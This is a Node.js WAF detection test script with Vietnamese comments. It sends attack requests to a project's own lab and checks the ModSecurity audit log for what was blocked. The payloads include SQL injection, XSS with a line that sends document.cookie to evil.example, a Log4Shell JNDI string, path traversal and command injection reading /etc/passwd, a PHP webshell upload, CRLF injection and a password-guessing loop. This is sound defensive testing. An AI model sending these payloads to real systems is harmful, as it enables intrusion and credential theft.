#!/usr/bin/env node
// Kiểm thử phát hiện/chặn của WAF (GĐ3a, PR.IP-1) — chỉ chạy với lab của dự án.
//   node docker/waf/tests/detection.mjs <nhãn> [baseUrl]      (WAF_AUDIT=0 nếu chạy không có WAF)
//   node docker/waf/tests/detection.mjs <nhãn> --only A-SQLI2  chạy MỘT ca (hoặc vài ca, cách nhau dấu phẩy), in gọn 1 dòng/ca, dùng để demo.
//     Chế độ --only không chạy phần dò mật khẩu, không ghi đè file kết quả đầy đủ; lưu X-Test-Id của ca cuối vào
//     docs/protect/raw/last-test-id.json để show-audit.mjs --last in log của đúng ca đó.
// Sau MỖI yêu cầu: đọc audit log JSON của ModSecurity, đối chiếu theo header X-Test-Id,
// trích Rule ID, thông điệp luật, anomaly score. Kết quả: docs/protect/raw/<nhãn>-detection.json
// Nhóm: attack (mong đợi bị chặn) | logic (lỗi logic/xác thực mà WAF không thấy; mong đợi đi qua).
// Phân loại: modsecurity = 403 và có Rule ID trong audit log | nginx = 400 do chính Nginx từ chối |
//            ung-dung = lọt qua WAF nhưng ứng dụng từ chối (4xx JSON) |
//            lot = đi tới ứng dụng | khong-truy-duoc = 403 nhưng không tìm thấy bản ghi audit (lỗi cần xem).
import { call, PASSWORD, setup, upload, png, q, label, base, auditFor, save, useAudit, flags } from './lib.mjs';

const { employee, admin, tid } = await setup();
const results = [];
const only = typeof flags.only === 'string' ? flags.only.split(',').map((s) => s.trim()) : null;
let lastRun = null;

function classify(r, audit) {
  const nonJson = !r.data;
  if (r.status === 403 && nonJson) return audit?.rules?.length ? 'modsecurity' : 'khong-truy-duoc';
  if (r.status === 400 && nonJson) return 'nginx';
  // Yêu cầu tới được ứng dụng nhưng ứng dụng từ chối bằng lỗi 4xx dạng JSON (ví dụ A-UPL2 → 415 sau GĐ3b)
  if (r.status >= 400 && r.status < 500 && r.data) return 'ung-dung';
  return 'lot';
}

async function record(c) {
  const r = await c.run();
  // Baseline chấp nhận mật khẩu yếu: đổi lại ngay để không làm hỏng tài khoản seed
  if (c.id === 'X-WEAKPW' && r.status === 200) {
    const t = await call('POST', '/api/auth/login', { json: { email: 'employee1@itdesk.local', password: 'abc123' } });
    await call('POST', '/api/auth/change-password', { token: t.data?.data?.token, json: { currentPassword: 'abc123', newPassword: PASSWORD } });
  }
  const audit = await auditFor(r.testId, c.group === 'attack' ? 3 : 1);
  const by = classify(r, audit);
  const blocked = by === 'modsecurity' || by === 'nginx';
  const ok = c.expect === 'block' ? by === 'modsecurity' || by === 'nginx' || by === 'ung-dung' : !blocked;
  results.push({
    id: c.id, group: c.group, owasp: c.owasp, desc: c.desc, expect: c.expect,
    status: r.status, blockedBy: by, pass: ok,
    ruleIds: audit?.rules.map((x) => x.id) ?? [],
    rules: audit?.rules ?? [],
    anomalyScore: audit?.anomalyScore ?? null,
    action: audit?.action ?? null,
    uniqueId: audit?.uniqueId ?? null,
    testId: r.testId,
  });
  const rid = audit?.rules.map((x) => x.id).join(',') || '-';
  lastRun = { caseId: c.id, testId: r.testId, label, at: new Date().toISOString() };
  if (only) {
    const who =
      by === 'modsecurity' ? 'ModSecurity CHẶN (403)' : by === 'nginx' ? 'Nginx từ chối (400)' : by === 'ung-dung' ? 'LỌT QUA WAF, ỨNG DỤNG từ chối (HTTP 4xx)' : 'LỌT QUA tới ứng dụng';
    console.log(`[${c.id}] ${c.desc} -> HTTP ${r.status} | ${who} | score=${audit?.anomalyScore ?? '-'} | rules=${rid} | X-Test-Id=${r.testId}`);
    return;
  }
  console.log(`${ok ? 'OK ' : 'LỖI'} ${c.id.padEnd(9)} ${String(r.status).padEnd(3)} ${by.padEnd(15)} score=${String(audit?.anomalyScore ?? '-').padEnd(3)} rules=${rid}  ${c.desc}`);
}

const cases = [
  { id: 'A-SQLI1', group: 'attack', owasp: 'A03', expect: 'block', desc: 'SQLi boolean trong tham số q', run: () => call('GET', `/api/tickets?q=${q("' OR 1=1--")}`, { token: employee }) },
  { id: 'A-SQLI2', group: 'attack', owasp: 'A03', expect: 'block', desc: 'SQLi UNION SELECT trong q', run: () => call('GET', `/api/tickets?q=${q("' UNION SELECT NULL,NULL,NULL--")}`, { token: employee }) },
  { id: 'A-SQLI3', group: 'attack', owasp: 'A03', expect: 'block', desc: 'SQLi stacked query trong q', run: () => call('GET', `/api/tickets?q=${q("1; DROP TABLE users--")}`, { token: employee }) },
  { id: 'A-SQLI4', group: 'attack', owasp: 'A03', expect: 'block', desc: 'SQLi đăng nhập (admin\'--) trong JSON body', run: () => call('POST', '/api/auth/login', { json: { email: "admin' OR '1'='1'--", password: 'x' } }) },
  { id: 'A-SQLI5', group: 'attack', owasp: 'A03', expect: 'block', desc: 'SQLi time-based (sleep) trong q', run: () => call('GET', `/api/tickets?q=${q("1' AND SLEEP(5)--")}`, { token: employee }) },
  { id: 'A-XSS1', group: 'attack', owasp: 'A03', expect: 'block', desc: 'XSS <script> trong q', run: () => call('GET', `/api/tickets?q=${q('<script>alert(1)</script>')}`, { token: employee }) },
  { id: 'A-XSS2', group: 'attack', owasp: 'A03', expect: 'block', desc: 'XSS <script> trong mô tả ticket (JSON body)', run: () => call('POST', '/api/tickets', { token: employee, json: { title: 'Tiêu đề thử nghiệm XSS', description: '<script>document.location="http://evil.example/?c="+document.cookie</script>', priority: 'low', categoryId: 1 } }) },
  { id: 'A-XSS3', group: 'attack', owasp: 'A03', expect: 'block', desc: 'XSS thuộc tính sự kiện (onerror) trong bình luận', run: () => call('POST', `/api/tickets/${tid}/comments`, { token: employee, json: { body: '<img src=x onerror=alert(document.domain)>' } }) },
  { id: 'A-XSS4', group: 'attack', owasp: 'A03', expect: 'block', desc: 'XSS javascript: URI trong bình luận', run: () => call('POST', `/api/tickets/${tid}/comments`, { token: employee, json: { body: '<a href="javascript:alert(1)">bấm vào</a>' } }) },
  { id: 'A-LFI1', group: 'attack', owasp: 'A01', expect: 'block', desc: 'Path traversal ../ trong đường dẫn', run: () => call('GET', '/api/attachments/..%2f..%2f..%2f..%2fetc%2fpasswd/download', { token: employee }) },
  { id: 'A-LFI2', group: 'attack', owasp: 'A01', expect: 'block', desc: 'Path traversal trong tham số q (/etc/passwd)', run: () => call('GET', `/api/tickets?q=${q('../../../../etc/passwd')}`, { token: employee }) },
  { id: 'A-RCE1', group: 'attack', owasp: 'A03', expect: 'block', desc: 'Command injection (;cat /etc/passwd) trong q', run: () => call('GET', `/api/tickets?q=${q(';cat /etc/passwd')}`, { token: employee }) },
  { id: 'A-RCE2', group: 'attack', owasp: 'A03', expect: 'block', desc: 'Command injection $(id) trong mô tả ticket', run: () => call('POST', '/api/tickets', { token: employee, json: { title: 'Kiểm thử lệnh hệ thống', description: 'Mô tả có chứa $(id) và `whoami` để thử', priority: 'low', categoryId: 1 } }) },
  { id: 'A-LOG4', group: 'attack', owasp: 'A06', expect: 'block', desc: 'Chuỗi JNDI (Log4Shell) trong header', run: () => call('GET', '/api/health', { headers: { 'X-Api-Version': '${jndi:ldap://evil.example/a}' } }) },
  { id: 'A-SCAN1', group: 'attack', owasp: 'A05', expect: 'block', desc: 'User-Agent của công cụ quét SQLi', run: () => call('GET', '/api/health', { headers: { 'User-Agent': 'sqlmap/1.7.2#stable (https://sqlmap.org)' } }) },
  { id: 'A-SCAN2', group: 'attack', owasp: 'A05', expect: 'block', desc: 'User-Agent của công cụ quét web (nikto)', run: () => call('GET', '/api/health', { headers: { 'User-Agent': 'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:001)' } }) },
  { id: 'A-FILE1', group: 'attack', owasp: 'A05', expect: 'block', desc: 'Truy cập tệp nhạy cảm /.env', run: () => call('GET', '/.env') },
  { id: 'A-FILE2', group: 'attack', owasp: 'A05', expect: 'block', desc: 'Truy cập thư mục /.git/config', run: () => call('GET', '/.git/config') },
  { id: 'A-UPL1', group: 'attack', owasp: 'A04', expect: 'block', desc: 'Tải lên webshell giả (.php)', run: () => call('POST', `/api/tickets/${tid}/attachments`, { token: employee, form: upload('shell.php', 'text/plain', '<?php system($_GET["c"]); ?>') }) },
  { id: 'A-UPL2', group: 'attack', owasp: 'A04', expect: 'block', desc: 'Tải lên nội dung <?php trong tệp .txt', run: () => call('POST', `/api/tickets/${tid}/attachments`, { token: employee, form: upload('ghichu.txt', 'text/plain', '<?php /* ITDESK TEST PAYLOAD */ ?>') }) },
  { id: 'A-PROTO1', group: 'attack', owasp: 'A03', expect: 'block', desc: 'Header injection (CRLF) trong tham số', run: () => call('GET', `/api/tickets?q=abc%0d%0aSet-Cookie:%20x=1`, { token: employee }) },
  { id: 'X-JWT', group: 'logic', owasp: 'A07', expect: 'allow', desc: 'Token JWT hạn 30 ngày vẫn dùng được (cấu hình JWT_EXPIRES_IN)', run: () => call('GET', '/api/auth/me', { token: employee }) },
  { id: 'X-CORS', group: 'logic', owasp: 'A05', expect: 'allow', desc: 'Origin lạ được phản hồi CORS (cấu hình CORS_ORIGINS)', run: () => call('GET', '/api/health', { headers: { Origin: 'http://evil.example' } }) },
  { id: 'X-WEAKPW', group: 'logic', owasp: 'A07', expect: 'allow', desc: 'Mật khẩu yếu bị từ chối hay chấp nhận (chính sách mật khẩu)', run: () => call('POST', '/api/auth/change-password', { token: employee, json: { currentPassword: PASSWORD, newPassword: 'abc123' } }) },
  { id: 'X-SWAGGER', group: 'logic', owasp: 'A05', expect: 'allow', desc: 'Swagger UI công khai /api/docs', run: () => call('GET', '/api/docs/') },
];

if (only) {
  const unknown = only.filter((id) => !cases.some((c) => c.id === id));
  if (unknown.length) {
    console.error(`Không có ca: ${unknown.join(', ')}. Các mã hợp lệ: ${cases.map((c) => c.id).join(' ')}`);
    process.exit(2);
  }
  for (const c of cases) if (only.includes(c.id)) await record(c);
  save('last-test-id', lastRun);
  process.exit(0);
}

for (const c of cases) await record(c);

// Dò mật khẩu: 12 lần sai liên tiếp tới một tài khoản (tần suất thấp)
const codes = [];
let brute;
for (let i = 0; i < 12; i++) {
  brute = await call('POST', '/api/auth/login', { json: { email: 'agent2@itdesk.local', password: `sai-mat-khau-${i}` } });
  codes.push(brute.status);
}
const bruteBlocked = codes.includes(403);
results.push({ id: 'X-BRUTE', group: 'logic', owasp: 'A07', desc: 'Dò mật khẩu 12 lần sai: ' + codes.join(','), expect: 'allow', status: codes.at(-1), blockedBy: bruteBlocked ? 'modsecurity' : 'lot', pass: !bruteBlocked, ruleIds: [], rules: [], anomalyScore: null, action: null, codes });
console.log(`${bruteBlocked ? 'LỖI' : 'OK '} X-BRUTE   ${codes.join(',')}`);

// Mở khóa agent2 nếu hardened đã khóa, để lần chạy sau không bị ảnh hưởng
const users = await call('GET', '/api/admin/users?q=agent2', { token: admin });
const list = users.data?.data?.items ?? users.data?.data ?? [];
const u = list.find?.((x) => x.email === 'agent2@itdesk.local');
if (u?.isLocked) await call('POST', `/api/admin/users/${u.id}/unlock`, { token: admin });

const att = results.filter((r) => r.group === 'attack');
const summary = {
  attackTotal: att.length,
  blockedByModSecurity: att.filter((r) => r.blockedBy === 'modsecurity').length,
  rejectedByNginx400: att.filter((r) => r.blockedBy === 'nginx').length,
  rejectedByApp: att.filter((r) => r.blockedBy === 'ung-dung').length,
  passed: att.filter((r) => r.blockedBy === 'lot').length,
  untraceable403: att.filter((r) => r.blockedBy === 'khong-truy-duoc').length,
  logicPassThrough: results.filter((r) => r.group === 'logic' && r.pass).length,
  logicTotal: results.filter((r) => r.group === 'logic').length,
};
console.log('\nTổng hợp:', JSON.stringify(summary));
save(`${label}-detection`, { label, base, at: new Date().toISOString(), auditCorrelation: useAudit, summary, results });
